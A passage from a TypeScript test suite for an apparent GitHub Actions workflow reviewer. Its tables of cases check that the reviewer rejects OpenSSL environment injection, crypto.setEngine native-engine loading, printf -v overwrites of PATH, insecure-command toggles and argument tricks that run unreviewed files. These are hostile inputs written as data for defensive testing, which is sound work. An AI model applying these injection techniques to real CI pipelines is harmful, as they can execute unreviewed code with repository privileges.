  const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n`,
    bindPosixShells: false, programs: [
      { id: 'action', path: 'action/action.yml', kind: 'composite-action', content: action },
      { id: 'inline', path: 'action/action.yml', kind: 'shell-program', content: action },
    ], edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' },
      { from: 'action', to: 'inline', role: 'run:composite:1' }] });
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
});

it('publisher-inventory-C25: review-2eb complete Git reader preserves distinct case-sensitive workflow paths', async () => {
  const upper = '.github/workflows/CI.yml', f = fixture({ workflowPath: upper });
  f.files.set(workflowPath, f.files.get(upper)!);
  const tree = f.retain(f.files); f.commits.set(f.proposal.destination.head, tree);
  f.observed.tree = f.document.destination.tree = tree;
  for (const unit of f.document.units) unit.tree = tree;
  f.document.workflows.push({ ...f.document.workflows[0], path: workflowPath, entryUnits: ['workflow-lower'] });
  f.document.units.push(...f.document.units.map(unit => ({ ...unit, id: unit.id.replace('-ci', '-lower'), path: workflowPath })));
  f.document.edges.push({ from: 'workflow-lower', to: 'shell-lower', role: 'run:inspect:1' });
  f.document.workflowSetSha256 = publisherInventoryWorkflowSetSha256(f.document.workflows);
  f.observed.workflows.push({ ...f.observed.workflows[0], path: workflowPath }); f.seal();
  await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
});

function shellSelectionFixture(command: string, reviewedPath: string, values: Record<string, string> = {}, workspace = false) {
  const action = 'runs:\n  using: composite\n  steps:\n    - run: bash "$GITHUB_ACTION_PATH/helper.sh" unreviewed\n      shell: bash\n';
  const checkout = 'runs: {using: composite, steps: []}\n';
  const workflow = `on: push\nenv: ${JSON.stringify(values)}\njobs:\n  inspect:\n    steps:\n`
    + (workspace ? `      - uses: actions/checkout@${'b'.repeat(40)}\n        with: {ref: "${'1'.repeat(40)}"}\n` : '')
    + `      - uses: owner/project/action@${'1'.repeat(40)}\n`;
  const f = fixture({ workflow, programs: [
    { id: 'action', path: 'action/action.yml', kind: 'composite-action', content: action },
    { id: 'inline', path: 'action/action.yml', kind: 'shell-program', content: action },
    { id: 'helper', path: 'action/helper.sh', kind: 'shell-program', content: command + '\n' },
    { id: 'reviewed', path: workspace ? reviewedPath : 'action/' + reviewedPath, kind: 'node-entrypoint', content: 'module.exports = "REVIEWED";\n' },
    ...(workspace ? [{ id: 'checkout', path: 'fixture-checkout/action.yml', kind: 'composite-action' as const, content: checkout }] : []),
  ], edges: [{ from: 'workflow-ci', to: 'action', role: `uses:inspect:${workspace ? 2 : 1}` },
    ...(workspace ? [{ from: 'workflow-ci', to: 'checkout', role: 'uses:inspect:1' }] : []),
    { from: 'action', to: 'inline', role: 'run:composite:1' }, { from: 'inline', to: 'helper', role: 'program:1' },
    { from: 'helper', to: 'reviewed', role: 'program:1' }] });
  f.files.set('action/aunreviewed.js', 'console.log("UNREVIEWED_EXECUTED");\n');
  if (workspace) f.files.delete('fixture-checkout/action.yml');
  const tree = f.retain(f.files); f.commits.set(f.proposal.destination.head, tree);
  f.observed.tree = f.document.destination.tree = tree;
  for (const unit of f.document.units) unit.tree = tree;
  if (workspace) {
    const checkoutTree = f.retain(new Map([['action.yml', checkout]]));
    f.commits.set('b'.repeat(40), checkoutTree);
    Object.assign(f.document.units.find(unit => unit.id === 'checkout')!, {
      repository: 'actions/checkout', repositoryId: 71, commit: 'b'.repeat(40), tree: checkoutTree, path: 'action.yml',
    });
    const source = f.document.units.find(unit => unit.id === 'workflow-ci')!;
    const anchor = { workflow: workflowPath, job: 'inspect', step: 1, input: 'with:ref', origin: 'literal' as const };
    f.document.inputs.push({ id: publisherInventorySha256(anchor), ...anchor, sourceFingerprint: publisherInventorySha256({
      kind: 'publisher-inventory-input-source', source: { repositoryId: source.repositoryId, commit: source.commit,
        path: source.path, contentSha256: source.contentSha256 }, definition: '1'.repeat(40), effectiveEnvironment: values, callerInputs: {}, variables: {} }) });
    const original = f.request.getMockImplementation()!;
    f.request.mockImplementation(async (route, parameters) => {
      if (parameters.owner !== 'actions' || parameters.repo !== 'checkout') return original(route, parameters);
      if (route === 'GET /repos/{owner}/{repo}') return { data: { id: 71, full_name: 'actions/checkout' } };
      return original(route, { ...parameters, owner: 'owner', repo: 'project' });
    });
  }
  bindRootEnvironment(f, values);
  return f;
}

it.each(['action/A.js', 'action/ACTION.yml'])(
  'publisher-inventory-C25: review-2eb exact Git source does not authorize ambiguous checkout file %s', async path => {
    const f = shellSelectionFixture('node "$GITHUB_ACTION_PATH/a.js"', 'a.js');
    f.files.set(path, path.endsWith('.yml') ? 'runs: { using: composite, steps: [] }\n' : 'module.exports = "OTHER";\n');
    const tree = f.retain(f.files); f.commits.set(f.proposal.destination.head, tree);
    f.observed.tree = f.document.destination.tree = tree;
    for (const unit of f.document.units) unit.tree = tree;
    f.seal();
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  });

it.each<{ name: string; executable: 'bash' | 'sh' | 'node'; argument?: string; file: string;
  workspace?: boolean; tail?: boolean; extended?: boolean; allowed: boolean }>([
  { name: 'bash option word', executable: 'bash', argument: '+e', file: '+e', workspace: true, tail: true, allowed: false },
  { name: 'sh option word', executable: 'sh', argument: '+e', file: '+e', workspace: true, tail: true, allowed: false },
  { name: 'bash extended option word', executable: 'bash', argument: '+O', file: '+O', workspace: true, tail: true, extended: true, allowed: false },
  { name: 'Node literal plus filename', executable: 'node', argument: '+e', file: '+e', workspace: true, allowed: true },
  { name: 'bash explicit relative plus filename', executable: 'bash', argument: './+e', file: '+e', workspace: true, allowed: true },
  { name: 'sh explicit relative plus filename', executable: 'sh', argument: './+e', file: '+e', workspace: true, allowed: true },
  { name: 'bash Action plus filename', executable: 'bash', file: '+e', allowed: true },
  { name: 'bash Action minus filename', executable: 'bash', file: '-e', allowed: true },
  { name: 'Node Action minus filename', executable: 'node', file: '-e', allowed: true },
  { name: 'Node explicit relative minus filename', executable: 'node', argument: './-e', file: '-e', workspace: true, allowed: true },
  { name: 'Node inspector invocation', executable: 'node', argument: 'inspect', file: 'inspect', workspace: true, tail: true, allowed: false },
  { name: 'Node explicit relative inspector filename', executable: 'node', argument: './inspect', file: 'inspect', workspace: true, allowed: true },
  { name: 'Node Action inspector filename', executable: 'node', file: 'inspect', allowed: true },
])('publisher-inventory-C27: review-b0 interpreter invocation preserves the actual file, $name', async row => {
  const argument = row.workspace ? row.argument! : `"$GITHUB_ACTION_PATH/${row.file}"`;
  const tail = row.tail ? (row.extended ? ' extglob' : '')
    + ` "$GITHUB_ACTION_PATH/aunreviewed.${row.executable === 'node' ? 'js' : 'sh'}"` : '';
  const f = shellSelectionFixture(row.executable + ' ' + argument + tail, row.file, {}, row.workspace);
  const unit = f.document.units.find(value => value.id === 'reviewed')!;
  const content = row.executable === 'node' ? 'console.log("REVIEWED");\n' : 'printf REVIEWED\n';
  unit.kind = row.executable === 'node' ? 'node-entrypoint' : 'shell-program';
  unit.blob = blob(content); unit.contentSha256 = hash(content);
  f.files.set(unit.path, content); f.files.set('action/aunreviewed.sh', 'printf UNREVIEWED\n');
  const tree = f.retain(f.files); f.commits.set(f.proposal.destination.head, tree);
  f.observed.tree = f.document.destination.tree = tree;
  for (const value of f.document.units) if (value.repositoryId === f.observed.target.id
    && value.commit === f.proposal.destination.head) value.tree = tree;
  f.seal();
  if (row.allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  else {
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  }
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});

it.each([
  {
    "name": "literal label",
    "selector": "ubuntu-latest",
    "allowed": true
  },
  {
    "name": "literal labels",
    "selector": [
      "self-hosted",
      "linux",
      "ARM64"
    ],
    "allowed": true
  },
  {
    "name": "literal group",
    "selector": {
      "group": "owned-runner-group"
    },
    "allowed": true
  },
  {
    "name": "literal group and label",
    "selector": {
      "group": "owned-runner-group",
      "labels": "linux"
    },
    "allowed": true
  },
  {
    "name": "literal group and labels",
    "selector": {
      "group": "owned-runner-group",
      "labels": [
        "linux",
        "ARM64"
      ]
    },
    "allowed": true
  },
  {
    "name": "literal labels object",
    "selector": {
      "labels": [
        "linux"
      ]
    },
    "allowed": true
  },
  {
    "name": "absent selector source only",
    "selector": null,
    "allowed": true
  },
  {
    "name": "dynamic input",
    "selector": "${{ inputs.runner }}",
    "allowed": false
  },
  {
    "name": "dynamic input label object",
    "selector": {
      "labels": "${{ inputs.runner }}"
    },
    "allowed": false
  },
  {
    "name": "dynamic event context",
    "selector": "${{ github.event.inputs.runner }}",
    "allowed": false
  },
  {
    "name": "embedded expression",
    "selector": "owned-${{ github.ref_name }}",
    "allowed": false
  },
  {
    "name": "dynamic label array",
    "selector": [
      "self-hosted",
      "${{ inputs.runner }}"
    ],
    "allowed": false
  },
  {
    "name": "dynamic input group",
    "selector": {
      "group": "${{ inputs.runner }}"
    },
    "allowed": false
  },
  {
    "name": "unknown object property",
    "selector": {
      "group": "owned",
      "future": "value"
    },
    "allowed": false
  },
  {
    "name": "nonstring label",
    "selector": [
      false
    ],
    "allowed": false
  },
  {
    "name": "empty labels",
    "selector": [],
    "allowed": false
  }
])('publisher-inventory-C29: review-b0 literal runner selector, $name', async row => {
  const workflow = { on: 'push', jobs: { inspect: { ...(row.selector === null ? {} : { 'runs-on': row.selector }),
    steps: [{ run: 'printf ok', shell: 'bash' }] } } };
  const f = fixture({ workflow: JSON.stringify(workflow) });
  if (row.allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  else {
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  }
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});

it.each<{ name: string; kind: string; values: Record<string, string>; program?: string; allowed: boolean }>([
  {
    "name": "direct startup config",
    "kind": "node",
    "values": {
      "OPENSSL_CONF": "/owned-absent/config.cnf"
    },
    "allowed": false
  },
  {
    "name": "lowercase runtime alias",
    "kind": "node",
    "values": {
      "openssl_conf": "/owned-absent/config.cnf"
    },
    "allowed": false
  },
  {
    "name": "mixed runtime alias",
    "kind": "node",
    "values": {
      "OpenSSL_Conf": "/owned-absent/config.cnf"
    },
    "allowed": false
  },
  {
    "name": "ordinary hash",
    "kind": "node",
    "values": {},
    "allowed": true
  },
  {
    "name": "custom inert namespace",
    "kind": "node",
    "values": {
      "CUSTOM_OPENSSL_CONFIG": "/owned-absent/config.cnf"
    },
    "allowed": true
  },
  {
    "name": "Action input namespace",
    "kind": "node",
    "values": {
      "INPUT_OPENSSL_CONF": "/owned-absent/config.cnf"
    },
    "allowed": true
  },
  {
    "name": "unrelated suffix",
    "kind": "node",
    "values": {
      "OPENSSL_CONF_NOTE": "owned"
    },
    "allowed": true
  },
  {
    "name": "inert text",
    "kind": "node",
    "values": {},
    "program": "module.exports=\"OPENSSL_CONF\";",
    "allowed": true
  },
  {
    "name": "Node shell child startup",
    "kind": "child",
    "values": {
      "OPENSSL_CONF": "/owned-absent/config.cnf"
    },
    "allowed": false
  },
  {
    "name": "Node shell child inert namespace",
    "kind": "child",
    "values": {
      "CUSTOM_OPENSSL_CONFIG": "/owned-absent/config.cnf"
    },
    "allowed": true
  },
  {
    "name": "POSIX-only literal config data",
    "kind": "shell",
    "values": {
      "OPENSSL_CONF": "owned-data"
    },
    "allowed": true
  },
  {
    "name": "POSIX-only custom data",
    "kind": "shell",
    "values": {
      "CUSTOM_OPENSSL_CONFIG": "owned-data"
    },
    "allowed": true
  },
  {
    "name": "node documented native loading OPENSSL_CONF_INCLUDE",
    "kind": "node",
    "values": {
      "OPENSSL_CONF_INCLUDE": "/owned-absent/native-config"
    },
    "allowed": false
  },
  {
    "name": "child documented native loading OPENSSL_CONF_INCLUDE",
    "kind": "child",
    "values": {
      "OPENSSL_CONF_INCLUDE": "/owned-absent/native-config"
    },
    "allowed": false
  },
  {
    "name": "POSIX-only inert OPENSSL_CONF_INCLUDE",
    "kind": "shell",
    "values": {
      "OPENSSL_CONF_INCLUDE": "owned-data"
    },
    "allowed": true
  },
  {
    "name": "node documented native loading OPENSSL_MODULES",
    "kind": "node",
    "values": {
      "OPENSSL_MODULES": "/owned-absent/native-config"
    },
    "allowed": false
  },
  {
    "name": "child documented native loading OPENSSL_MODULES",
    "kind": "child",
    "values": {
      "OPENSSL_MODULES": "/owned-absent/native-config"
    },
    "allowed": false
  },
  {
    "name": "POSIX-only inert OPENSSL_MODULES",
    "kind": "shell",
    "values": {
      "OPENSSL_MODULES": "owned-data"
    },
    "allowed": true
  },
  {
    "name": "node documented native loading OPENSSL_ENGINES",
    "kind": "node",
    "values": {
      "OPENSSL_ENGINES": "/owned-absent/native-config"
    },
    "allowed": false
  },
  {
    "name": "child documented native loading OPENSSL_ENGINES",
    "kind": "child",
    "values": {
      "OPENSSL_ENGINES": "/owned-absent/native-config"
    },
    "allowed": false
  },
  {
    "name": "POSIX-only inert OPENSSL_ENGINES",
    "kind": "shell",
    "values": {
      "OPENSSL_ENGINES": "owned-data"
    },
    "allowed": true
  },
  {
    "name": "command-only unrelated config name",
    "kind": "node",
    "values": {
      "OPENSSL_CONFIG": "owned-data"
    },
    "allowed": true
  }
])('publisher-inventory-C28: review-693 startup configuration, $name', async row => {
  const source = row.program ?? 'const c=require("node:crypto");module.exports=c.createHash("sha256").update("owned").digest("hex");';
  const f = row.kind === 'child' ? shellSelectionFixture('node "$GITHUB_ACTION_PATH/a.js"', 'a.js', row.values)
    : row.kind === 'shell' ? fixture({ workflow: 'on: push\nenv: ' + JSON.stringify(row.values)
      + '\njobs:\n  inspect:\n    steps:\n      - run: printf ok\n        shell: bash\n' })
    : nodeAction(source, undefined, 'env: ' + JSON.stringify(row.values) + '\n');
  if (row.kind !== 'child') bindRootEnvironment(f, row.values);
  if (row.allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  else {
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  }
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});

it.each<{ name: string; scope: string; field: string; value: unknown; values?: Record<string, string>; allowed: boolean }>([
  {
    "name": "existing secret condition",
    "scope": "step",
    "field": "if",
    "value": "${{ env.TOKEN != '' }}",
    "allowed": false,
    "values": {
      "TOKEN": "${{ secrets.TOKEN }}"
    }
  },
  {
    "name": "literal condition",
    "scope": "step",
    "field": "if",
    "value": true,
    "allowed": true
  },
  {
    "name": "bound condition",
    "scope": "step",
    "field": "if",
    "value": "${{ env.MODE == 'allow' }}",
    "allowed": true,
    "values": {
      "MODE": "allow"
    }
  },
  {
    "name": "secret step continuation",
    "scope": "step",
    "field": "continue-on-error",
    "value": "${{ env.TOKEN != '' }}",
    "allowed": false,
    "values": {
      "TOKEN": "${{ secrets.TOKEN }}"
    }
  },
  {
    "name": "unbound step continuation",
    "scope": "step",
    "field": "continue-on-error",
    "value": "${{ env.MISSING }}",
    "allowed": false
  },
  {
    "name": "literal true continuation",
    "scope": "step",
    "field": "continue-on-error",
    "value": true,
    "allowed": true
  },
  {
    "name": "literal false continuation",
    "scope": "step",
    "field": "continue-on-error",
    "value": false,
    "allowed": true
  },
  {
    "name": "bound step continuation",
    "scope": "step",
    "field": "continue-on-error",
    "value": "${{ env.MODE == 'allow' }}",
    "allowed": true,
    "values": {
      "MODE": "allow"
    }
  },
  {
    "name": "runtime job continuation",
    "scope": "job",
    "field": "continue-on-error",
    "value": "${{ inputs.allow_failure }}",
    "allowed": false
  },
  {
    "name": "literal job continuation",
    "scope": "job",
    "field": "continue-on-error",
    "value": false,
    "allowed": true
  },
  {
    "name": "source-bound job continuation",
    "scope": "job",
    "field": "continue-on-error",
    "value": "${{ github.repository_id == '42' }}",
    "allowed": true
  },
  {
    "name": "secret step timeout",
    "scope": "step",
    "field": "timeout-minutes",
    "value": "${{ fromJSON(env.TOKEN) }}",
    "allowed": false,
    "values": {
      "TOKEN": "${{ secrets.TOKEN }}"
    }
  },
  {
    "name": "unbound step timeout",
    "scope": "step",
    "field": "timeout-minutes",
    "value": "${{ env.MISSING }}",
    "allowed": false
  },
  {
    "name": "literal step timeout",
    "scope": "step",
    "field": "timeout-minutes",
    "value": 5,
    "allowed": true
  },
  {
    "name": "bound step timeout",
    "scope": "step",
    "field": "timeout-minutes",
    "value": "${{ fromJSON(env.MINUTES) }}",
    "allowed": true,
    "values": {
      "MINUTES": "5"
    }
  },
  {
    "name": "runtime job timeout",
    "scope": "job",
    "field": "timeout-minutes",
    "value": "${{ inputs.duration }}",
    "allowed": false
  },
  {
    "name": "literal job timeout",
    "scope": "job",
    "field": "timeout-minutes",
    "value": 10,
    "allowed": true
  },
  {
    "name": "source-bound job timeout",
    "scope": "job",
    "field": "timeout-minutes",
    "value": "${{ github.repository_id == '42' && 5 || 10 }}",
    "allowed": true
  },
  {
    "name": "unsupported background execution",
    "scope": "step",
    "field": "background",
    "value": true,
    "allowed": false
  },
  {
    "name": "explicit sequential execution",
    "scope": "step",
    "field": "background",
    "value": false,
    "allowed": true
  }
])('publisher-inventory-C30: review-693 closed workflow controls, $name', async row => {
  const validation: Record<string, unknown> = { run: 'test 1 = 2', shell: 'bash' };
  const inspect: Record<string, unknown> = { 'runs-on': 'ubuntu-latest', steps: [validation, { run: 'printf later', shell: 'bash' }] };
  if (row.scope === 'step') validation[row.field] = row.value;
  else inspect[row.field] = row.value;
  const workflow = { on: { workflow_dispatch: { inputs: { allow_failure: { type: 'boolean', default: false }, duration: { type: 'number', default: 5 } } } },
    env: row.values ?? {}, jobs: { inspect, after: { needs: 'inspect', 'runs-on': 'ubuntu-latest', steps: [{ run: 'printf after', shell: 'bash' }] } } };
  const f = fixture({ workflow: JSON.stringify(workflow), edges: [
    { from: 'workflow-ci', to: 'shell-ci', role: 'run:inspect:1' },
    { from: 'workflow-ci', to: 'shell-ci', role: 'run:inspect:2' },
    { from: 'workflow-ci', to: 'shell-ci', role: 'run:after:1' },
  ] });
  bindRootEnvironment(f, row.values ?? {});
  if (row.allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  else {
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  }
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});

const nativeUtilityCases: readonly { name: string; program: string; allowed: boolean }[] = [
  {
    "name": "static namespace loading node:crypto",
    "program": "const utility=require(\"node:crypto\");utility.setEngine(\"/owned-absent/native-engine.so\");",
    "allowed": false
  },
  {
    "name": "inline loading node:crypto",
    "program": "require(\"node:crypto\").setEngine(\"/owned-absent/native-engine.so\");",
    "allowed": false
  },
  {
    "name": "static namespace loading crypto",
    "program": "const utility=require(\"crypto\");utility.setEngine(\"/owned-absent/native-engine.so\");",
    "allowed": false
  },
  {
    "name": "inline loading crypto",
    "program": "require(\"crypto\").setEngine(\"/owned-absent/native-engine.so\");",
    "allowed": false
  },
  {
    "name": "destructured loading alias",
    "program": "const {setEngine: operation}=require(\"node:crypto\");operation(\"/owned-absent/native-engine.so\");",
    "allowed": false
  },
  {
    "name": "ESM named loading alias",
    "program": "import {setEngine as operation} from \"node:crypto\";operation(\"/owned-absent/native-engine.so\");",
    "allowed": false
  },
  {
    "name": "ESM default loading",
    "program": "import utility from \"node:crypto\";utility.setEngine(\"/owned-absent/native-engine.so\");",
    "allowed": false
  },
  {
    "name": "ESM namespace loading",
    "program": "import * as utility from \"node:crypto\";utility.setEngine(\"/owned-absent/native-engine.so\");",
    "allowed": false
  },
  {
    "name": "namespace enumeration",
    "program": "const utility=require(\"node:crypto\");module.exports=Object.values(utility);",
    "allowed": false
  },
  {
    "name": "inline enumeration",
    "program": "module.exports=Object.values(require(\"node:crypto\"));",
    "allowed": false
  },
  {
    "name": "namespace escape",
    "program": "const utility=require(\"node:crypto\");module.exports=utility;",
    "allowed": false
  },
  {
    "name": "namespace alias escape",
    "program": "const utility=require(\"node:crypto\");const alias=utility;module.exports=alias;",
    "allowed": false
  },
  {
    "name": "rest namespace escape",
    "program": "const {createHash,...remaining}=require(\"node:crypto\");module.exports=remaining;",
    "allowed": false
  },
  {
    "name": "default namespace export",
    "program": "import utility from \"node:crypto\";export default utility;",
    "allowed": false
  },
  {
    "name": "exported namespace declaration",
    "program": "export const utility=require(\"node:crypto\");",
    "allowed": false
  },
  {
    "name": "direct namespace export",
    "program": "module.exports=require(\"node:crypto\");",
    "allowed": false
  },
  {
    "name": "star reexport",
    "program": "export * from \"node:crypto\";",
    "allowed": false
  },
  {
    "name": "loading reexport",
    "program": "export {setEngine as operation} from \"node:crypto\";",
    "allowed": false
  },
  {
    "name": "deferred namespace escape",
    "program": "import(\"node:crypto\").then(value=>Object.values(value));",
    "allowed": false
  },
  {
    "name": "await namespace escape",
    "program": "const utility=await import(\"node:crypto\");export default utility;",
    "allowed": false
  },
  {
    "name": "await loading",
    "program": "const {setEngine: operation}=await import(\"node:crypto\");operation(\"/owned-absent/native-engine.so\");",
    "allowed": false
  },
  {
    "name": "namespace safe hash",
    "program": "const utility=require(\"node:crypto\");module.exports=utility.createHash(\"sha256\").update(\"owned\").digest(\"hex\");",
    "allowed": true
  },
  {
    "name": "bare namespace safe hash",
    "program": "const utility=require(\"crypto\");module.exports=utility.createHash(\"sha256\").update(\"owned\").digest(\"hex\");",
    "allowed": true
  },
  {
    "name": "inline safe hash",
    "program": "module.exports=require(\"node:crypto\").hash(\"sha256\",\"owned\");",
    "allowed": true
  },
  {
    "name": "destructured safe hash alias",
    "program": "const {createHash: operation}=require(\"node:crypto\");module.exports=operation(\"sha256\").update(\"owned\").digest(\"hex\");",
    "allowed": true
  },
  {
    "name": "ESM safe named alias",
    "program": "import {createHash as operation} from \"node:crypto\";export default operation(\"sha256\").update(\"owned\").digest(\"hex\");",
    "allowed": true
  },
  {
    "name": "ESM safe default",
    "program": "import utility from \"node:crypto\";export default utility.randomUUID();",
    "allowed": true
  },
  {
    "name": "ESM safe namespace",
    "program": "import * as utility from \"node:crypto\";export default utility.randomBytes(8);",
    "allowed": true
  },
  {
    "name": "static bracket export",
    "program": "const utility=require(\"node:crypto\");module.exports=utility[\"createHmac\"](\"sha256\",\"owned\").update(\"data\").digest(\"hex\");",
    "allowed": true
  },
  {
    "name": "safe function alias",
    "program": "const utility=require(\"node:crypto\");const hash=utility.createHash;module.exports=hash(\"sha256\").update(\"owned\").digest(\"hex\");",
    "allowed": true
  },
  {
    "name": "safe named reexport",
    "program": "export {createHash as digest} from \"node:crypto\";",
    "allowed": true
  },
  {
    "name": "safe awaited destructuring",
    "program": "const {createHash: operation}=await import(\"node:crypto\");module.exports=operation(\"sha256\");",
    "allowed": true
  },
  {
    "name": "safe awaited namespace",
    "program": "const utility=await import(\"node:crypto\");module.exports=utility.timingSafeEqual(Buffer.from(\"a\"),Buffer.from(\"a\"));",
    "allowed": true
  },
  {
    "name": "safe inline awaited namespace",
    "program": "module.exports=(await import(\"node:crypto\")).randomUUID();",
    "allowed": true
  },
  {
    "name": "inert loading name",
    "program": "const text=\"setEngine\";module.exports=text;",
    "allowed": true
  },
  {
    "name": "local same named member",
    "program": "const local={setEngine(value){return value;}};module.exports=local.setEngine(\"owned\");",
    "allowed": true
  },
  {
    "name": "shadowed namespace binding",
    "program": "const utility=require(\"node:crypto\");function owned(utility){return utility.setEngine(\"owned\");}module.exports=utility.randomUUID();",
    "allowed": true
  },
  {
    "name": "side effect import",
    "program": "import \"node:crypto\";export const value=1;",
    "allowed": true
  },
  {
    "name": "discarded require",
    "program": "require(\"node:crypto\");module.exports=1;",
    "allowed": true
  },
  {
    "name": "unused namespace",
    "program": "const utility=require(\"node:crypto\");module.exports=1;",
    "allowed": true
  },
  {
    "name": "safe function export",
    "program": "const {createHash}=require(\"node:crypto\");module.exports=createHash;",
    "allowed": true
  },
  {
    "name": "safe literal default binding",
    "program": "const {randomUUID: operation=()=>\"owned\"}=require(\"node:crypto\");module.exports=operation();",
    "allowed": true
  },
  {
    "name": "ESM named default namespace",
    "program": "import {default as utility} from \"node:crypto\";export default utility.createHash(\"sha256\");",
    "allowed": true
  },
  {
    "name": "namespace destructuring",
    "program": "const utility=require(\"node:crypto\");const {createHash: operation}=utility;module.exports=operation(\"sha256\");",
    "allowed": true
  },
  {
    "name": "safe namespace alias",
    "program": "const utility=require(\"node:crypto\");const alias=utility;module.exports=alias.randomUUID();",
    "allowed": true
  },
  {
    "name": "quoted destructuring key",
    "program": "const {\"randomUUID\": operation}=require(\"node:crypto\");module.exports=operation();",
    "allowed": true
  },
  {
    "name": "static computed destructuring key",
    "program": "const {[\"randomUUID\"]: operation}=require(\"node:crypto\");module.exports=operation();",
    "allowed": true
  },
  {
    "name": "loading through namespace alias",
    "program": "const utility=require(\"node:crypto\");const alias=utility;alias.setEngine(\"/owned-absent/native-engine.so\");",
    "allowed": false
  },
  {
    "name": "exported namespace alias",
    "program": "const utility=require(\"node:crypto\");export const alias=utility;",
    "allowed": false
  },
  {
    "name": "namespace assignment replacement",
    "program": "let utility=require(\"node:crypto\");utility={randomUUID(){return \"owned\";}};module.exports=utility.randomUUID();",
    "allowed": false
  }
];

it.each(nativeUtilityCases)('publisher-inventory-C28: review-b0 native utility capabilities, $name', async row => {
  const f = nodeAction(row.program);
  if (row.allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  else {
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  }
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});

it.each<{ name: string; command: string; values?: Record<string, string>; allowed: boolean }>([
  { name: 'printf assignment', command: 'printf -v TARGET %s aunreviewed.js', allowed: false },
  { name: 'printf joined assignment', command: 'printf -vTARGET %s aunreviewed.js', allowed: false },
  { name: 'printf bound assignment option', command: 'printf "$OPTION" TARGET %s aunreviewed.js', values: { OPTION: '-v' }, allowed: false },
  { name: 'printf count assignment', command: 'printf %n TARGET', allowed: false },
  { name: 'printf count after option terminator', command: 'printf -- %n TARGET', allowed: false },
  { name: 'printf count after ordinary conversion', command: 'printf %s%n text TARGET', allowed: false },
  { name: 'printf count after literal percent', command: 'printf %%%n TARGET', allowed: false },
  { name: 'printf decorated count', command: 'printf %+08n TARGET', allowed: false },
  { name: 'printf length-decorated count', command: 'printf %hn TARGET', allowed: false },
  { name: 'printf bound count format', command: 'printf "$FORMAT" TARGET', values: { FORMAT: '%n' }, allowed: false },
  { name: 'printf changes executable lookup', command: 'printf -v PATH %s /unreviewed', allowed: false },
  { name: 'printf runtime Action path is not a bound format', command: 'printf "$GITHUB_ACTION_PATH" TARGET', allowed: false },
  { name: 'printf ordinary string', command: 'printf %s text', allowed: true },
  { name: 'printf newline string', command: 'printf "%s\\n" text', allowed: true },
  { name: 'printf escaped count spelling', command: 'printf %%n TARGET', allowed: true },
  { name: 'printf twice escaped count spelling', command: 'printf %%%%n TARGET', allowed: true },
  { name: 'printf count spelling is only data', command: 'printf %b %n', allowed: true },
  { name: 'printf option spelling is a literal format', command: 'printf -- -v', allowed: true },
  { name: 'printf option spelling is only data', command: 'printf %s -v', allowed: true },
  { name: 'printf numeric conversion', command: 'printf %08d 2', allowed: true },
  { name: 'printf strftime newline is not assignment', command: 'printf "%(%Y%n)T" -1', allowed: true },
  { name: 'printf runtime Action path is ordinary data', command: 'printf %s "$GITHUB_ACTION_PATH"', allowed: true },
  { name: 'previous-argument shell variable', command: 'echo aunreviewed.js; printf %s "$_"', values: { _: 'a.js' }, allowed: false },
  { name: 'shell-owned user identity', command: 'printf %s "$UID"', values: { UID: 'a.js' }, allowed: false },
  { name: 'shell-generated random value', command: 'printf %s "$RANDOM"', values: { RANDOM: 'a.js' }, allowed: false },
  { name: 'provider repository overrides YAML', command: 'printf %s "$GITHUB_REPOSITORY"', values: { GITHUB_REPOSITORY: 'claimed' }, allowed: false },
  { name: 'provider OS overrides YAML', command: 'printf %s "$RUNNER_OS"', values: { RUNNER_OS: 'claimed' }, allowed: false },
  { name: 'legacy environment output commands enabled', command: 'echo harmless', values: { ACTIONS_ALLOW_UNSECURE_COMMANDS: 'true' }, allowed: false },
  { name: 'pure unary test', command: 'test -n literal', allowed: true },
  { name: 'pure bracket equality', command: '[ literal = literal ]', allowed: true },
  { name: 'pure numeric test', command: 'test 2 -eq 2', allowed: true },
  { name: 'test variable introspection', command: 'test -v TARGET', allowed: false },
  { name: 'test nameref introspection', command: 'test -R TARGET', allowed: false },
  { name: 'printf empty literal format', command: 'printf ""', allowed: true },
  { name: 'printf missing format', command: 'printf', allowed: false },
  { name: 'printf incomplete conversion', command: 'printf "%"', allowed: false },
  { name: 'printf unmodeled conversion', command: 'printf %Z text', allowed: false },
  { name: 'printf argument width', command: 'printf "%*s" 4 text', allowed: true },
  { name: 'printf literal precision', command: 'printf %.2s text', allowed: true },
  { name: 'printf argument precision', command: 'printf "%.*s" 2 text', allowed: true },
